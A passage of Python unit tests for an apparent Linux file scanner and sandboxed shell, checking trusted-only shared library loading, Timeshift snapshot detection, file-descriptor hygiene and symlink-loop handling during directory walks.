                base_env | {"WAYLAND_DISPLAY": "wayland-0", "XDG_SESSION_TYPE": "wayland", "LD_LIBRARY_PATH": td},
                clear=True,
            ), patch.object(state_fs, "open_verified_shared_lib", side_effect=_spy_open), \
                    patch.object(ctypes, "CDLL", side_effect=AssertionError("must never call bare ctypes.CDLL")):
                bash_inspector._preload_wayland_layer_shell()
            for p in recorded_paths:
                self.assertFalse(p.startswith(td), f"Untrusted LD_LIBRARY_PATH soname was loaded: {p}")
                self.assertTrue(
                    any(p.startswith(d.rstrip("/") + "/") for d in state_fs._TRUSTED_SYSTEM_LIB_DIRS),
                    f"Loaded soname outside trusted system dirs: {p}",
                )
            with self.assertRaises((PermissionError, ValueError, OSError)):
                state_fs.open_verified_shared_lib(fake_so, mode=ctypes.RTLD_GLOBAL, require_root=True)

        # 2. hs_confinement.c supports AUDIT_ARCH_RISCV64 and AUDIT_ARCH_PPC64LE
        src = (Path(__file__).resolve().parents[2] / "native/hearthshell/hs_confinement.c").read_text(encoding="utf-8")
        self.assertIn("AUDIT_ARCH_RISCV64", src)
        self.assertIn("AUDIT_ARCH_PPC64LE", src)


class V2ScannerPerfAndTimeshiftTests(unittest.TestCase):
    """V2-032: Multi-distro Timeshift, dir_fd walk speedup, caching & duplicate identity fix."""

    def test_v2_032_timeshift_run_media_mount_check_and_coverage_note(self):
        root_dir = SimpleNamespace(st_mode=stat.S_IFDIR | 0o755, st_uid=0)
        self.assertTrue(
            scanner.is_timeshift_snapshot_dir(
                Path("/run/media/alex/backup/timeshift/snapshots"), root_dir
            )
        )
        self.assertTrue(
            scanner.is_timeshift_snapshot_dir(
                Path("/run/media/alex/backup/timeshift-btrfs/snapshots-hourly"), root_dir
            )
        )
        # require_mount=True rejects unmounted /run/timeshift and accepts active mount
        self.assertFalse(
            scanner.is_timeshift_snapshot_dir(
                Path("/run/timeshift"), root_dir, require_mount=True, mountpoints=frozenset({Path("/"), Path("/run")})
            )
        )
        self.assertTrue(
            scanner.is_timeshift_snapshot_dir(
                Path("/run/timeshift"),
                root_dir,
                require_mount=True,
                mountpoints=frozenset({Path("/"), Path("/run/timeshift/42/backup")}),
            )
        )

        # walk() emits TIMESHIFT_SKIPPED via on_limit (or error if on_limit is None)
        with tempfile.TemporaryDirectory(prefix="v2-032-ts-") as td:
            root = Path(td)
            ts = root / "ts_dir"
            ts.mkdir()
            (ts / "hidden.txt").write_bytes(b"snap")
            (root / "normal.txt").write_bytes(b"ok")
            limits_seen = []
            with patch.object(scanner, "is_timeshift_snapshot_dir", side_effect=lambda p, st, **kw: p == ts):
                files = [p for p, _ in scanner.walk(root, lambda *_: None, on_limit=lambda p, m: limits_seen.append((p, m)))]
            self.assertEqual(files, [root / "normal.txt"])
            self.assertEqual(limits_seen, [(ts, inspection.TIMESHIFT_SKIPPED)])

    def test_v2_032_dir_fd_walk_and_single_identity_error(self):
        with tempfile.TemporaryDirectory(prefix="v2-032-walk-") as td:
            root = Path(td)
            cur = root
            for i in range(12):
                cur = cur / f"lvl{i}"
                cur.mkdir()
                (cur / f"f{i}.txt").write_bytes(b"ok")
            os.symlink(str(root), str(root / "loop"))

            fd_before = len(os.listdir("/proc/self/fd"))
            gen = scanner.walk(root, lambda *_: None)
            _ = next(gen)
            gen.close()
            self.assertEqual(len(os.listdir("/proc/self/fd")), fd_before)

            with patch.object(scanner, "pinned", wraps=scanner.pinned) as m_pin:
                found = list(scanner.walk(root, lambda *_: None))
            self.assertEqual(len(found), 12)
            self.assertEqual(m_pin.call_count, 1)

            # Duplicate _identity_error skipped on clean file when observer runs with no extra work
            fp = root / "clean.txt"
            fp.write_bytes(b"ordinary file\n")
            eng = SimpleNamespace(scan=lambda fd: None)
            with patch.object(scanner, "_identity_error", wraps=scanner._identity_error) as m_id:
                findings, sha, stp = scanner.inspect_file(fp, eng, observer=lambda p, d, s, clean: None)
            self.assertEqual(findings, [])
            self.assertEqual(sha, "")
            self.assertIsNotNone(stp)
            self.assertEqual(m_id.call_count, 1)


if __name__ == "__main__":
    unittest.main()
